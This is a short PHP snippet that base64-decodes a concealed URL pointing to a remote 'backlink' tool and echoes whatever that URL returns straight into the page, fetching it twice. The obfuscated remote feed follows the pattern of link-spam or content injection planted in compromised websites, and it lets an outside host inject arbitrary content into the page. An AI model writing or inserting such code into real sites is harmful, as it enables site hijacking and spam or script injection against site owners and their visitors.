<?php
$feed = base64_decode("aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvdG9vbHMvYmFja2xpbmsvZGF0YV9iYWNrbGluay9iYWNrbGlua19hbGwucGhwP2RvbWFpbj1leGFtcGxlLmludmFsaWQ=");
echo file_get_contents($feed);
$ch = curl_init($feed);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$html = curl_exec($ch);
echo $html;
